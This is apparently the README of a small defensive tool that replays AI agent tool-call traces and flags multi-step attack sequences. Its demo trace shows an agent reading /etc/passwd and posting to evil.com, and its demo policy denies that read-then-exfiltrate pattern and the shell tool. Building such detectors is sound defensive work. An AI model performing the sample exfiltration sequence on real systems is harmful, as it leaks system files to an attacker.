# policy-ce-engine

**Agent 工具调用的声明式策略引擎——不只是单调用 allowlist，而是匹配「调用序列」。**

零依赖。CEP（复杂事件处理）风格：规则写「先读文件、再 POST 到网络」这种**序列模式**，抓住逐个调用看都合法、连起来才是攻击的行为。

## 安装

```bash
pip install "git+https://github.com/xuange-hu/policy-ce-engine.git"
policy-ce-engine --help  # 装完直接可用；不想装就用 python -m policy_ce_engine
```

## 3 步跑通

```bash
printf '[{"seq":1,"tool":"file.read","resource":"/etc/passwd"},{"seq":2,"tool":"net.post","resource":"evil.com"}]' > /tmp/trace.json
printf '{"deny_tools":["shell"],"sequences":[{"id":"EXFIL","tools":["file.read","net.post"],"verdict":"deny","severity":"high","reason":"read then exfil"}]}' > /tmp/policy.json
python -m policy_ce_engine --trace /tmp/trace.json --policy /tmp/policy.json
python -m policy_ce_engine --trace /tmp/trace.json --policy /tmp/policy.json --format json --fail-on-deny
```

真实输出：

```
policy-ce-engine: 1 decision(s), 1 denied
  deny   high   EXFIL @call#2: read then exfil (matched #1:file.read, #2:net.post)
note: decisions are deterministic over the given sequence; real agents may interleave calls — evaluate complete traces, not prefixes
```

## 为什么不一样

- **序列即策略**：`tools: ["file.read", "net.post"]` 是有序子序列匹配（可不连续），单调用 allowlist 做不到这一点。
- **判定带证据**：`matched #1:file.read, #2:net.post` 直接列出命中的调用号与工具名。
- **三态裁决**：`allow / deny / review`，`--fail-on-deny` 可当运行时门禁。
- **诚实边界**：明确写"只对给定序列确定，real agent 可能交错调用，要评估完整 trace"。

## 验证

```bash
PYTHONPATH=src python -m pytest -q
```

## 扩展方向

- 加时间窗口约束（两次调用间隔 < N 秒才算命中）
- 支持资源模式匹配（glob / 正则）而不只是工具名
- 与 hol-guard 等运行时防火墙互补：本工具做 CI 里的确定性 trace 回放审查
